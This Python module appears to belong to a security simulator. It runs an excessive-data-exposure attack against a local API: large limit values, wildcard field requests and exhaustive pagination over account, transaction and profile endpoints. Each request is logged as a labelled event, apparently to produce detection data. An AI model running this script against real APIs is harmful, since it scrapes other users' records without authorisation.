"""
Data Exposure Attack — ?limit=10000, ?fields=*, pagination abuse.

Usage:
    python -m simulator.attacks.data_exposure --target http://localhost:8080
"""
from __future__ import annotations

import argparse
import asyncio
import json
import random
import time
import uuid

import httpx

RNG = random.Random(42)
ATTACKER_USER = "user_012"
PASSWORD = "password"


async def run(
    target: str = "http://localhost:8080",
    output: str | None = None,
) -> dict:
    """Run excessive data exposure attack."""
    async with httpx.AsyncClient(timeout=60.0) as client:
        print(f"[*] Logging in as {ATTACKER_USER}...")
        resp = await client.post(
            f"{target}/api/v1/auth/login",
            json={"username": ATTACKER_USER, "password": PASSWORD},
        )
        resp.raise_for_status()
        token = resp.json()["token"]
        headers = {"Authorization": f"Bearer {token}"}

        results = []
        print(f"\n{'='*60}")
        print(f"  EXCESSIVE DATA EXPOSURE — Large limit & pagination abuse")
        print(f"{'='*60}\n")

        # Phase 1: Request absurdly large limits
        large_limits = [1000, 5000, 10000, 50000]
        for limit in large_limits:
            for endpoint in ["/api/v1/accounts", "/api/v1/accounts/1001/transactions"]:
                t0 = time.perf_counter()
                resp = await client.get(
                    f"{target}{endpoint}",
                    headers=headers,
                    params={"limit": str(limit)},
                )
                elapsed = (time.perf_counter() - t0) * 1000
                body = resp.json() if resp.status_code == 200 else {}
                record_count = len(body.get("data", []))
                resp_size = len(resp.content)

                results.append({
                    "event_id": uuid.uuid4().hex,
                    "ts": time.time(),
                    "path": endpoint,
                    "limit": limit,
                    "status": resp.status_code,
                    "record_count": record_count,
                    "resp_size": resp_size,
                    "latency_ms": round(elapsed, 2),
                    "label": "EXCESSIVE_DATA_EXPOSURE",
                })
                print(f"  [EXPOSURE] {endpoint}?limit={limit} → {resp.status_code} "
                      f"({record_count} records, {resp_size} bytes, {elapsed:.1f}ms)")
                await asyncio.sleep(0.3)

        # Phase 2: Wildcard field requests
        for endpoint in ["/api/v1/accounts", "/api/v1/users/user_001/profile"]:
            t0 = time.perf_counter()
            resp = await client.get(
                f"{target}{endpoint}",
                headers=headers,
                params={"fields": "*", "include": "all"},
            )
            elapsed = (time.perf_counter() - t0) * 1000
            results.append({
                "event_id": uuid.uuid4().hex,
                "ts": time.time(),
                "path": endpoint,
                "query": "fields=*",
                "status": resp.status_code,
                "resp_size": len(resp.content),
                "latency_ms": round(elapsed, 2),
                "label": "EXCESSIVE_DATA_EXPOSURE",
            })
            print(f"  [EXPOSURE] {endpoint}?fields=* → {resp.status_code} "
                  f"({len(resp.content)} bytes)")
            await asyncio.sleep(0.3)

        # Phase 3: Pagination abuse — exhaust all pages
        print(f"\n  --- Pagination exhaustion ---")
        offset = 0
        page_size = 100
        total_records = 0
        for page in range(50):
            t0 = time.perf_counter()
            resp = await client.get(
                f"{target}/api/v1/accounts",
                headers=headers,
                params={"limit": str(page_size), "offset": str(offset)},
            )
            elapsed = (time.perf_counter() - t0) * 1000
            body = resp.json() if resp.status_code == 200 else {}
            records = body.get("data", [])
            total_records += len(records)

            results.append({
                "event_id": uuid.uuid4().hex,
                "ts": time.time(),
                "path": "/api/v1/accounts",
                "offset": offset,
                "limit": page_size,
                "status": resp.status_code,
                "record_count": len(records),
                "latency_ms": round(elapsed, 2),
                "label": "EXCESSIVE_DATA_EXPOSURE",
            })

            if page % 10 == 0:
                print(f"  [PAGINATION] Page {page}: offset={offset}, "
                      f"got {len(records)} records (total: {total_records})")

            if len(records) < page_size:
                break
            offset += page_size
            await asyncio.sleep(0.1)

        summary = {
            "attack": "Excessive Data Exposure",
            "total_requests": len(results),
            "total_records_retrieved": total_records,
            "max_limit_tested": max(large_limits),
        }

        print(f"\n{'='*60}")
        print(f"  DATA EXPOSURE RESULTS")
        print(f"  Requests: {summary['total_requests']}")
        print(f"  Total records retrieved: {summary['total_records_retrieved']}")
        print(f"{'='*60}\n")

        if output:
            with open(output, "w") as f:
                json.dump({"summary": summary, "events": results}, f, indent=2)

        return summary


def main():
    parser = argparse.ArgumentParser(description="Data Exposure Attack")
    parser.add_argument("--target", default="http://localhost:8080")
    parser.add_argument("--output", default=None)
    args = parser.parse_args()
    asyncio.run(run(target=args.target, output=args.output))


if __name__ == "__main__":
    main()
